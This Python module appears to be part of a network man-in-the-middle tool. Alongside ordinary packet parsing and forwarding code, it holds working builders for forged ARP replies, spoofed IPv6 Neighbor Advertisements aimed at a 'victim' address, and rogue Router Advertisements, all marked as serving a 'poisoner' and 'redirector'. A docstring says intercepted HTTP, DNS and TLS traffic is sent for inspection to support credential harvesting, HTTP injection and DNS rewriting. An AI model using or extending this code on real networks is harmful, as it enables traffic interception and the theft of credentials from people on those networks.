"""Byte-level packet parsing and rewriting — zero scapy on the hot path.

All functions operate on raw ``bytes`` / ``memoryview`` and return plain
Python types. A complete forward decision + rewrite takes ~2 µs vs ~100 µs
through scapy, enabling line-rate forwarding on commodity hardware.

Design goals:
- Single-pass parse with minimal allocations
- IPv4 + IPv6 + ARP + ICMPv6 ND support
- Checksum recompute without Python loops (struct.unpack)
- Decision helper to keep scapy only for "interesting" packets
"""

from __future__ import annotations

import socket
import struct
from dataclasses import dataclass
from typing import Optional

# --------------------------------------------------------------------------- #
# Ethernet constants
# --------------------------------------------------------------------------- #
ETH_HDR = 14
ETH_P_IP   = 0x0800
ETH_P_IPV6 = 0x86DD
ETH_P_ARP  = 0x0806
ETH_P_VLAN = 0x8100
ETH_P_QINQ = 0x88A8

# IP protocol numbers
IPPROTO_ICMP  = 1
IPPROTO_TCP   = 6
IPPROTO_UDP   = 17
IPPROTO_ICMPV6 = 58
IPPROTO_FRAGMENT = 44

# ICMPv6 types
ICMPV6_NS = 135   # Neighbor Solicitation
ICMPV6_NA = 136   # Neighbor Advertisement
ICMPV6_RS = 133   # Router Solicitation
ICMPV6_RA = 134   # Router Advertisement
ICMPV6_REDIRECT = 137

# TCP flags
TCP_FIN = 0x01
TCP_SYN = 0x02
TCP_RST = 0x04
TCP_PSH = 0x08
TCP_ACK = 0x10
TCP_URG = 0x20

# ARP
ARP_OP_REQUEST = 1
ARP_OP_REPLY   = 2


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #
def mac_to_bytes(mac: str) -> bytes:
    """'aa:bb:cc:dd:ee:ff' -> 6 bytes."""
    return bytes(int(b, 16) for b in mac.split(":"))


def mac_to_str(mac: bytes) -> str:
    return ":".join(f"{b:02x}" for b in mac)


def ip4_to_str(b: bytes) -> str:
    return socket.inet_ntoa(b)


def ip6_to_str(b: bytes) -> str:
    return socket.inet_ntop(socket.AF_INET6, b)


def ip4_to_bytes(s: str) -> bytes:
    return socket.inet_aton(s)


def ip6_to_bytes(s: str) -> bytes:
    return socket.inet_pton(socket.AF_INET6, s)


def _csum16(data: memoryview) -> int:
    """Ones-complement sum of 16-bit words (network byte order)."""
    n = len(data)
    s = 0
    # fast path for even length: struct.unpack
    if n >= 20 and n % 2 == 0:
        words = struct.unpack(f"!{n//2}H", data)
        for w in words:
            s += w
    else:
        # generic loop
        i = 0
        while i + 1 < n:
            s += (data[i] << 8) | data[i + 1]
            i += 2
        if i < n:  # odd byte
            s += data[i] << 8
    # fold carries
    while s > 0xFFFF:
        s = (s & 0xFFFF) + (s >> 16)
    return s


def ipv4_checksum(header: memoryview) -> int:
    """RFC 791 header checksum (header must have checksum field zeroed)."""
    s = _csum16(header)
    return (~s) & 0xFFFF


# --------------------------------------------------------------------------- #
# Parse result
# --------------------------------------------------------------------------- #
@dataclass(slots=True)
class Frame:
    """Parsed frame — only the fields the forwarder/inspectors need."""
    raw: bytes                    # original bytes (for fast re-inject)
    dst_mac: bytes                # 6 bytes
    src_mac: bytes                # 6 bytes
    ethertype: int
    vlan: int                     # 0 or VLAN tag
    l3: str                       # 'ipv4' | 'ipv6' | 'arp' | 'other'
    src_b: bytes                  # packed IP (4 or 16 bytes)
    dst_b: bytes                  # packed IP
    ttl: int                      # IPv4 TTL / IPv6 Hop Limit
    proto: int                    # IP protocol (TCP/UDP/ICMP/...)
    sport: int                    # TCP/UDP source port (0 if N/A)
    dport: int                    # TCP/UDP dest port
    tcp_flags: int                # TCP flags (0 if not TCP)
    payload_off: int              # offset into raw where L4 payload starts
    payload_len: int              # length of L4 payload
    total_len: int                # IP total length (IPv4) or payload_len (IPv6)
    ip_off: int                   # offset of IP header in raw
    transport_off: int            # offset of TCP/UDP/ICMP header
    arp: Optional[dict] = None    # {op, psrc_b, pdst_b, hwsrc, hwdst} if ARP
    icmp6_type: int = 0
    icmp6_target_b: bytes = b""

    # convenience string accessors (computed lazily via property)
    @property
    def src(self) -> str:
        if self.l3 == "ipv4":
            return ip4_to_str(self.src_b)
        if self.l3 == "ipv6":
            return ip6_to_str(self.src_b)
        if self.l3 == "arp" and self.arp:
            return ip4_to_str(self.arp["psrc_b"])
        return ""

    @property
    def dst(self) -> str:
        if self.l3 == "ipv4":
            return ip4_to_str(self.dst_b)
        if self.l3 == "ipv6":
            return ip6_to_str(self.dst_b)
        if self.l3 == "arp" and self.arp:
            return ip4_to_str(self.arp["pdst_b"])
        return ""

    @property
    def src_mac_s(self) -> str:
        return mac_to_str(self.src_mac)

    @property
    def dst_mac_s(self) -> str:
        return mac_to_str(self.dst_mac)


# --------------------------------------------------------------------------- #
# Main parse
# --------------------------------------------------------------------------- #
def parse(raw: bytes) -> Optional[Frame]:
    """Parse Ethernet+IP(+ARP)+TCP/UDP/ICMP headers. Returns None if malformed."""
    if len(raw) < ETH_HDR:
        return None

    mv = memoryview(raw)
    dst_mac = mv[0:6].tobytes()
    src_mac = mv[6:12].tobytes()
    ethertype = (mv[12] << 8) | mv[13]
    off = ETH_HDR
    vlan = 0

    # handle single/double VLAN
    while ethertype in (ETH_P_VLAN, ETH_P_QINQ):
        if off + 4 > len(mv):
            return None
        vlan = ((mv[off] << 8) | mv[off + 1]) & 0x0FFF
        ethertype = (mv[off + 2] << 8) | mv[off + 3]
        off += 4

    # -------------------------------------------------------- ARP
    if ethertype == ETH_P_ARP:
        if off + 28 > len(mv):
            return None
        # ARP: htype2 ptype2 hlen1 plen1 oper2 sha6 spa4 tha6 tpa4
        oper = (mv[off + 6] << 8) | mv[off + 7]
        hwsrc = mv[off + 8:off + 14].tobytes()
        psrc = mv[off + 14:off + 18].tobytes()
        hwdst = mv[off + 18:off + 24].tobytes()
        pdst = mv[off + 24:off + 28].tobytes()
        return Frame(
            raw=raw, dst_mac=dst_mac, src_mac=src_mac,
            ethertype=ethertype, vlan=vlan, l3="arp",
            src_b=psrc, dst_b=pdst, ttl=0, proto=0,
            sport=0, dport=0, tcp_flags=0,
            payload_off=off + 28, payload_len=0, total_len=0,
            ip_off=off, transport_off=off,
            arp={"op": oper, "psrc_b": psrc, "pdst_b": pdst,
                 "hwsrc": hwsrc, "hwdst": hwdst},
        )

    # -------------------------------------------------------- IPv4
    if ethertype == ETH_P_IP:
        if off + 20 > len(mv):
            return None
        ip_off = off
        ver_ihl = mv[off]
        ihl = (ver_ihl & 0x0F) * 4
        if ihl < 20 or off + ihl > len(mv):
            return None
        total_len = (mv[off + 2] << 8) | mv[off + 3]
        proto = mv[off + 9]
        ttl = mv[off + 8]
        src_b = mv[off + 12:off + 16].tobytes()
        dst_b = mv[off + 16:off + 20].tobytes()

        # fragment check — if fragmented (MF or offset != 0), L4 not present
        frag_off = (mv[off + 6] << 8) | mv[off + 7]
        is_fragment = (frag_off & 0x3FFF) != 0 or (frag_off & 0x2000) != 0

        transport_off = off + ihl
        sport = dport = 0
        tcp_flags = 0
        payload_off = transport_off
        payload_len = 0

        if not is_fragment and transport_off + 4 <= len(mv):
            if proto == IPPROTO_TCP:
                if transport_off + 20 <= len(mv):
                    sport = (mv[transport_off] << 8) | mv[transport_off + 1]
                    dport = (mv[transport_off + 2] << 8) | mv[transport_off + 3]
                    doff = (mv[transport_off + 12] >> 4) * 4
                    tcp_flags = mv[transport_off + 13]
                    payload_off = transport_off + doff
                    payload_len = max(0, total_len - ihl - doff)
            elif proto == IPPROTO_UDP:
                if transport_off + 8 <= len(mv):
                    sport = (mv[transport_off] << 8) | mv[transport_off + 1]
                    dport = (mv[transport_off + 2] << 8) | mv[transport_off + 3]
                    udp_len = (mv[transport_off + 4] << 8) | mv[transport_off + 5]
                    payload_off = transport_off + 8
                    payload_len = max(0, udp_len - 8)
            elif proto == IPPROTO_ICMP:
                payload_off = transport_off + 8
                payload_len = max(0, total_len - ihl - 8)

        return Frame(
            raw=raw, dst_mac=dst_mac, src_mac=src_mac,
            ethertype=ethertype, vlan=vlan, l3="ipv4",
            src_b=src_b, dst_b=dst_b, ttl=ttl, proto=proto,
            sport=sport, dport=dport, tcp_flags=tcp_flags,
            payload_off=payload_off, payload_len=payload_len, total_len=total_len,
            ip_off=ip_off, transport_off=transport_off,
        )

    # -------------------------------------------------------- IPv6
    if ethertype == ETH_P_IPV6:
        if off + 40 > len(mv):
            return None
        ip_off = off
        # IPv6 fixed header: ver/tc/fl(4) payload_len(2) next_hdr(1) hop_limit(1) src(16) dst(16)
        payload_len = (mv[off + 4] << 8) | mv[off + 5]
        nxt_hdr = mv[off + 6]
        hlim = mv[off + 7]
        src_b = mv[off + 8:off + 24].tobytes()
        dst_b = mv[off + 24:off + 40].tobytes()

        # Skip extension headers (Hop-by-Hop, Routing, Fragment, Dest Opts)
        transport_off = off + 40
        proto = nxt_hdr
        ext_off = transport_off
        frag_off = 0
        fragment = False
        while proto in (0, 43, 44, 60):  # HBH, Routing, Fragment, DestOpt
            if ext_off + 8 > len(mv):
                return None
            nxt = mv[ext_off]
            hdr_len = (mv[ext_off + 1] + 1) * 8
            if proto == IPPROTO_FRAGMENT:
                fragment = True
                frag_off = (mv[ext_off + 2] << 8) | mv[ext_off + 3]
            proto = nxt
            ext_off += hdr_len
        transport_off = ext_off

        sport = dport = 0
        tcp_flags = 0
        payload_off = transport_off
        payload_len = 0
        icmp6_type = 0
        icmp6_target_b = b""

        if not fragment and transport_off + 4 <= len(mv):
            if proto == IPPROTO_TCP:
                if transport_off + 20 <= len(mv):
                    sport = (mv[transport_off] << 8) | mv[transport_off + 1]
                    dport = (mv[transport_off + 2] << 8) | mv[transport_off + 3]
                    doff = (mv[transport_off + 12] >> 4) * 4
                    tcp_flags = mv[transport_off + 13]
                    payload_off = transport_off + doff
                    payload_len = max(0, payload_len - (transport_off - (off + 40)) - doff)
            elif proto == IPPROTO_UDP:
                if transport_off + 8 <= len(mv):
                    sport = (mv[transport_off] << 8) | mv[transport_off + 1]
                    dport = (mv[transport_off + 2] << 8) | mv[transport_off + 3]
                    udp_len = (mv[transport_off + 4] << 8) | mv[transport_off + 5]
                    payload_off = transport_off + 8
                    payload_len = max(0, udp_len - 8)
            elif proto == IPPROTO_ICMPV6:
                if transport_off + 4 <= len(mv):
                    icmp6_type = mv[transport_off]
                    # NS/NA have target address at offset 8
                    if icmp6_type in (ICMPV6_NS, ICMPV6_NA) and transport_off + 24 <= len(mv):
                        icmp6_target_b = mv[transport_off + 8:transport_off + 24].tobytes()
                    payload_off = transport_off + 8
                    payload_len = max(0, payload_len - (transport_off - (off + 40)) - 8)

        return Frame(
            raw=raw, dst_mac=dst_mac, src_mac=src_mac,
            ethertype=ethertype, vlan=vlan, l3="ipv6",
            src_b=src_b, dst_b=dst_b, ttl=hlim, proto=proto,
            sport=sport, dport=dport, tcp_flags=tcp_flags,
            payload_off=payload_off, payload_len=payload_len, total_len=payload_len + 40,
            ip_off=ip_off, transport_off=transport_off,
            icmp6_type=icmp6_type, icmp6_target_b=icmp6_target_b,
        )

    # -------------------------------------------------------- Other
    return Frame(
        raw=raw, dst_mac=dst_mac, src_mac=src_mac,
        ethertype=ethertype, vlan=vlan, l3="other",
        src_b=b"", dst_b=b"", ttl=0, proto=0,
        sport=0, dport=0, tcp_flags=0,
        payload_off=off, payload_len=0, total_len=0,
        ip_off=off, transport_off=off,
    )


# --------------------------------------------------------------------------- #
# Fast forward rewrite
# --------------------------------------------------------------------------- #
def forward_bytes(
    raw: bytes,
    new_src_mac: bytes,
    new_dst_mac: bytes,
    dec_ttl: bool = True,
) -> Optional[bytes]:
    """Rewrite MAC addresses and decrement TTL/HopLimit. Returns new bytes or None."""
    if len(raw) < ETH_HDR:
        return None
    mv = memoryview(raw)
    ethertype = (mv[12] << 8) | mv[13]
    off = ETH_HDR

    # skip VLAN tags to find IP header
    while ethertype in (ETH_P_VLAN, ETH_P_QINQ):
        if off + 4 > len(mv):
            return None
        ethertype = (mv[off + 2] << 8) | mv[off + 3]
        off += 4

    # need mutable copy
    out = bytearray(raw)
    out[0:6] = new_dst_mac
    out[6:12] = new_src_mac

    if ethertype == ETH_P_IP:
        if off + 20 > len(out):
            return None
        ip_off = off
        ver_ihl = out[off]
        ihl = (ver_ihl & 0x0F) * 4
        if ihl < 20:
            return None
        if dec_ttl:
            ttl = out[off + 8]
            if ttl <= 1:
                return None
            out[off + 8] = ttl - 1
        # zero and recompute header checksum
        ck_off = off + 10
        out[ck_off] = 0
        out[ck_off + 1] = 0
        hdr = memoryview(out)[off:off + ihl]
        cksum = ipv4_checksum(hdr)
        out[ck_off] = (cksum >> 8) & 0xFF
        out[ck_off + 1] = cksum & 0xFF
        return bytes(out)

    if ethertype == ETH_P_IPV6:
        if off + 40 > len(out):
            return None
        if dec_ttl:
            hlim = out[off + 7]
            if hlim <= 1:
                return None
            out[off + 7] = hlim - 1
        return bytes(out)

    # ARP / other: just MAC swap
    return bytes(out)


# --------------------------------------------------------------------------- #
# Build helpers (for poisoner, redirector)
# --------------------------------------------------------------------------- #
def build_arp_reply(
    target_ip: str, target_mac: str, sender_ip: str, sender_mac: str
) -> bytes:
    """Construct ARP reply (op=2) Ethernet frame."""
    eth = bytearray(ETH_HDR + 28)
    eth[0:6] = mac_to_bytes(target_mac)
    eth[6:12] = mac_to_bytes(sender_mac)
    eth[12:14] = struct.pack("!H", ETH_P_ARP)
    # ARP
    arp_off = ETH_HDR
    eth[arp_off:arp_off+2] = struct.pack("!H", 1)      # htype
    eth[arp_off+2:arp_off+4] = struct.pack("!H", ETH_P_IP)  # ptype
    eth[arp_off+4] = 6                                   # hlen
    eth[arp_off+5] = 4                                   # plen
    eth[arp_off+6:arp_off+8] = struct.pack("!H", ARP_OP_REPLY)
    eth[arp_off+8:arp_off+14] = mac_to_bytes(sender_mac)
    eth[arp_off+14:arp_off+18] = ip4_to_bytes(sender_ip)
    eth[arp_off+18:arp_off+24] = mac_to_bytes(target_mac)
    eth[arp_off+24:arp_off+28] = ip4_to_bytes(target_ip)
    return bytes(eth)


def build_arp_request(
    target_ip: str, target_mac: str, sender_ip: str, sender_mac: str
) -> bytes:
    eth = bytearray(ETH_HDR + 28)
    eth[0:6] = mac_to_bytes(target_mac)
    eth[6:12] = mac_to_bytes(sender_mac)
    eth[12:14] = struct.pack("!H", ETH_P_ARP)
    arp_off = ETH_HDR
    eth[arp_off:arp_off+2] = struct.pack("!H", 1)
    eth[arp_off+2:arp_off+4] = struct.pack("!H", ETH_P_IP)
    eth[arp_off+4] = 6
    eth[arp_off+5] = 4
    eth[arp_off+6:arp_off+8] = struct.pack("!H", ARP_OP_REQUEST)
    eth[arp_off+8:arp_off+14] = mac_to_bytes(sender_mac)
    eth[arp_off+14:arp_off+18] = ip4_to_bytes(sender_ip)
    eth[arp_off+18:arp_off+24] = mac_to_bytes(target_mac)
    eth[arp_off+24:arp_off+28] = ip4_to_bytes(target_ip)
    return bytes(eth)


def build_ndp_na(
    spoof_ip: str, victim_ip: str, victim_mac: str,
    sender_ip: str, sender_mac: str,
    router_flag: bool = False, solicited_flag: bool = True, override_flag: bool = True,
) -> bytes:
    """Construct an IPv6 Neighbor Advertisement (ICMPv6 type 136).

    Tells ``victim_ip`` that ``spoof_ip`` lives at ``sender_mac``:

        Ether(dst=victim_mac, src=sender_mac)
        IPv6(src=sender_ip, dst=victim_ip)
        ICMPv6 NA(target=spoof_ip, TLL=sender_mac)
    """
    eth = bytearray(ETH_HDR + 40 + 32)  # ICMPv6 NA (24) + TLL option (8)
    eth[0:6] = mac_to_bytes(victim_mac)
    eth[6:12] = mac_to_bytes(sender_mac)
    eth[12:14] = struct.pack("!H", ETH_P_IPV6)
    # IPv6 header
    ip_off = ETH_HDR
    eth[ip_off] = 0x60  # version=6, tc=0, fl=0
    eth[ip_off+1] = 0
    eth[ip_off+2] = 0
    eth[ip_off+3] = 0
    eth[ip_off+4:ip_off+6] = struct.pack("!H", 32)  # payload len = NA + option
    eth[ip_off+6] = IPPROTO_ICMPV6
    eth[ip_off+7] = 255  # hop limit
    eth[ip_off+8:ip_off+24] = ip6_to_bytes(sender_ip)
    eth[ip_off+24:ip_off+40] = ip6_to_bytes(victim_ip)
    # ICMPv6 NA
    icmp_off = ip_off + 40
    flags = 0
    if router_flag:    flags |= 0x80
    if solicited_flag: flags |= 0x40
    if override_flag:  flags |= 0x20
    eth[icmp_off] = ICMPV6_NA
    eth[icmp_off+1] = 0  # code
    eth[icmp_off+2:icmp_off+4] = struct.pack("!H", 0)  # csum placeholder
    eth[icmp_off+4] = flags
    eth[icmp_off+5:icmp_off+8] = b"\x00\x00\x00"  # reserved
    eth[icmp_off+8:icmp_off+24] = ip6_to_bytes(spoof_ip)  # target address
    # Target Link-Layer Address option
    opt_off = icmp_off + 24
    eth[opt_off] = 2  # type
    eth[opt_off+1] = 1  # length (in units of 8 bytes)
    eth[opt_off+2:opt_off+8] = mac_to_bytes(sender_mac)
    # ICMPv6 checksum (pseudo-header + ICMPv6)
    pseudo = (
        ip6_to_bytes(sender_ip) + ip6_to_bytes(victim_ip) +
        struct.pack("!I", 32) + b"\x00\x00\x00" + bytes([IPPROTO_ICMPV6])
    )
    icmp_data = memoryview(eth)[icmp_off:icmp_off+32]
    s = _csum16(pseudo) + _csum16(icmp_data)
    while s > 0xFFFF:
        s = (s & 0xFFFF) + (s >> 16)
    cksum = (~s) & 0xFFFF
    eth[icmp_off+2] = (cksum >> 8) & 0xFF
    eth[icmp_off+3] = cksum & 0xFF
    return bytes(eth)


def solicited_node_multicast(ip6: str) -> tuple[str, bytes]:
    """Return (IPv6 solicited-node address, Ethernet multicast MAC) for *ip6*."""
    packed = ip6_to_bytes(ip6)
    last3 = packed[-3:]
    # ff02::1:ffXX:XXXX uses the low-order 24 bits of the target address.
    addr = "ff02::1:ff%02x:%02x%02x" % (last3[0], last3[1], last3[2])
    mac = b"\x33\x33\xff" + last3
    return addr, mac


def build_ndp_ns(
    target_ip: str, sender_ip: str, sender_mac: str
) -> bytes:
    """Construct IPv6 Neighbor Solicitation (ICMPv6 type 135).

    Sent to the target's solicited-node multicast group so the owner answers
    with its link-layer address.
    """
    snm_ip, snm_mac = solicited_node_multicast(target_ip)
    eth = bytearray(ETH_HDR + 40 + 32)  # ICMPv6 NS (24) + SLL option (8)
    eth[0:6] = snm_mac
    eth[6:12] = mac_to_bytes(sender_mac)
    eth[12:14] = struct.pack("!H", ETH_P_IPV6)
    ip_off = ETH_HDR
    eth[ip_off] = 0x60
    eth[ip_off+1] = 0
    eth[ip_off+2] = 0
    eth[ip_off+3] = 0
    eth[ip_off+4:ip_off+6] = struct.pack("!H", 32)
    eth[ip_off+6] = IPPROTO_ICMPV6
    eth[ip_off+7] = 255
    eth[ip_off+8:ip_off+24] = ip6_to_bytes(sender_ip)
    eth[ip_off+24:ip_off+40] = ip6_to_bytes(snm_ip)
    icmp_off = ip_off + 40
    eth[icmp_off] = ICMPV6_NS
    eth[icmp_off+1] = 0
    eth[icmp_off+2:icmp_off+4] = struct.pack("!H", 0)
    eth[icmp_off+4:icmp_off+8] = b"\x00\x00\x00\x00"  # reserved
    eth[icmp_off+8:icmp_off+24] = ip6_to_bytes(target_ip)  # target address
    opt_off = icmp_off + 24
    eth[opt_off] = 1  # source link-layer address
    eth[opt_off+1] = 1
    eth[opt_off+2:opt_off+8] = mac_to_bytes(sender_mac)
    # checksum
    pseudo = (
        ip6_to_bytes(sender_ip) + ip6_to_bytes(snm_ip) +
        struct.pack("!I", 32) + b"\x00\x00\x00" + bytes([IPPROTO_ICMPV6])
    )
    icmp_data = memoryview(eth)[icmp_off:icmp_off+32]
    s = _csum16(pseudo) + _csum16(icmp_data)
    while s > 0xFFFF:
        s = (s & 0xFFFF) + (s >> 16)
    cksum = (~s) & 0xFFFF
    eth[icmp_off+2] = (cksum >> 8) & 0xFF
    eth[icmp_off+3] = cksum & 0xFF
    return bytes(eth)


def build_ndp_ra(
    src_ip: str,
    src_mac: str,
    prefix: str,
    prefix_len: int = 64,
    router_lifetime: int = 10,
    hop_limit: int = 64,
) -> bytes:
    """Construct IPv6 Router Advertisement (ICMPv6 type 134).

    Sent to ff02::1 (all-nodes multicast) with dst MAC 33:33:00:00:00:01.
    """
    # Ether + IPv6 + ICMPv6 RA (16) + SLLA (8) + MTU (8) + Prefix Info (32)
    eth = bytearray(ETH_HDR + 40 + 64)
    # dst MAC = all-nodes multicast
    eth[0:6] = b"\x33\x33\x00\x00\x00\x01"
    eth[6:12] = mac_to_bytes(src_mac)
    eth[12:14] = struct.pack("!H", ETH_P_IPV6)
    ip_off = ETH_HDR
    # IPv6 header
    eth[ip_off] = 0x60
    eth[ip_off+1] = 0
    eth[ip_off+2] = 0
    eth[ip_off+3] = 0
    # payload length = ICMPv6 RA (16) + Prefix Info (32) + SLLA (8) + MTU (8) = 64
    eth[ip_off+4:ip_off+6] = struct.pack("!H", 64)
    eth[ip_off+6] = IPPROTO_ICMPV6
    eth[ip_off+7] = 255  # hop limit
    eth[ip_off+8:ip_off+24] = ip6_to_bytes(src_ip)
    eth[ip_off+24:ip_off+40] = ip6_to_bytes("ff02::1")
    # ICMPv6 RA
    icmp_off = ip_off + 40
    eth[icmp_off] = ICMPV6_RA
    eth[icmp_off+1] = 0  # code
    eth[icmp_off+2:icmp_off+4] = struct.pack("!H", 0)  # csum placeholder
    eth[icmp_off+4] = hop_limit  # cur hop limit
    eth[icmp_off+5] = 0x00  # flags: M=0, O=0 (we are not a DHCPv6 server)
    eth[icmp_off+6:icmp_off+8] = struct.pack("!H", router_lifetime)
    eth[icmp_off+8:icmp_off+12] = struct.pack("!I", 2592000)  # reachable time
    eth[icmp_off+12:icmp_off+16] = struct.pack("!I", 604800)  # retrans timer
    # Options
    opt_off = icmp_off + 16
    # Source Link-Layer Address (type=1, len=1)
    eth[opt_off] = 1
    eth[opt_off+1] = 1
    eth[opt_off+2:opt_off+8] = mac_to_bytes(src_mac)
    opt_off += 8
    # MTU option (type=5, len=1)
    eth[opt_off] = 5
    eth[opt_off+1] = 1
    eth[opt_off+2:opt_off+4] = b"\x00\x00"  # reserved
    eth[opt_off+4:opt_off+8] = struct.pack("!I", 1500)
    opt_off += 8
    # Prefix Information (type=3, len=4)
    eth[opt_off] = 3
    eth[opt_off+1] = 4
    eth[opt_off+2] = prefix_len
    eth[opt_off+3] = 0xC0  # L=1 (on-link), A=1 (autonomous)
    eth[opt_off+4:opt_off+8] = struct.pack("!I", 2592000)  # valid lifetime
    eth[opt_off+8:opt_off+12] = struct.pack("!I", 604800)   # preferred lifetime
    eth[opt_off+12:opt_off+16] = b"\x00\x00\x00\x00"        # reserved
    eth[opt_off+16:opt_off+32] = ip6_to_bytes(prefix)
    opt_off += 32
    # ICMPv6 checksum
    pseudo = (
        ip6_to_bytes(src_ip) + ip6_to_bytes("ff02::1") +
        struct.pack("!I", 64) + b"\x00\x00\x00" + bytes([IPPROTO_ICMPV6])
    )
    icmp_data = memoryview(eth)[icmp_off:opt_off]
    s = _csum16(pseudo) + _csum16(icmp_data)
    while s > 0xFFFF:
        s = (s & 0xFFFF) + (s >> 16)
    cksum = (~s) & 0xFFFF
    eth[icmp_off+2] = (cksum >> 8) & 0xFF
    eth[icmp_off+3] = cksum & 0xFF
    return bytes(eth)


# --------------------------------------------------------------------------- #
# Fast-path eligibility
# --------------------------------------------------------------------------- #
HTTP_PORTS = {80, 8080, 8000, 8081, 8888}
TLS_PORTS = {443, 8443, 4433}

def needs_scapy(
    f: Frame,
    redirect_active: bool,
    http_inject_enabled: bool,
    dns_rules_active: bool,
) -> bool:
    """True if this packet must go through the scapy pipeline for inspection.

    The fast path is for *bulk* forwarding only. Anything the operator expects
    to see in the UI has to be materialised as a scapy packet, even when no
    rewrite rule is armed — otherwise passive DNS logging, HTTP URL/title
    capture and credential harvesting would produce nothing in native mode.

    Fast-path (return False) when:
      - Pure forwarding of a flow we do not inspect (bulk TLS data, UDP, ICMP)
      - Not ARP / ICMPv6-ND (NDP spoofer needs to see every ND frame)

    Slow path (return True) when:
      - ARP or ICMPv6 neighbour discovery
      - DNS (UDP/53) — logged and optionally rewritten
      - HTTP on a known cleartext port with a payload — URLs, titles, creds
      - TLS ClientHello on 443/8443/4433 — SNI for the sites view
    """
    if f.l3 == "arp":
        return True
    if f.l3 == "ipv6" and f.icmp6_type in (ICMPV6_NS, ICMPV6_NA, ICMPV6_RA, ICMPV6_RS):
        return True
    if f.proto == IPPROTO_UDP and (f.sport == 53 or f.dport == 53):
        return True
    if f.proto == IPPROTO_TCP and f.payload_len > 0:
        if f.dport in HTTP_PORTS or f.sport in HTTP_PORTS:
            return True
        if f.dport in TLS_PORTS or f.sport in TLS_PORTS:
            # TLS ClientHello: only the first payload packet carries SNI.
            # Some stacks do not set PSH on the ClientHello, so also accept a
            # handshake record (0x16) at the start of the payload.
            if f.tcp_flags & TCP_PSH:
                return True
            try:
                if f.raw[f.payload_off:f.payload_off + 1] == b"\x16":
                    return True
            except Exception:
                pass
    return False


__all__ = [
    "Frame", "parse", "forward_bytes",
    "build_arp_reply", "build_arp_request",
    "build_ndp_na", "build_ndp_ns", "build_ndp_ra", "solicited_node_multicast",
    "needs_scapy",
    "mac_to_bytes", "mac_to_str", "ip4_to_str", "ip6_to_str",
    "ip4_to_bytes", "ip6_to_bytes",
    "ETH_P_IP", "ETH_P_IPV6", "ETH_P_ARP",
    "ICMPV6_NS", "ICMPV6_NA", "ICMPV6_RA", "ICMPV6_RS",
]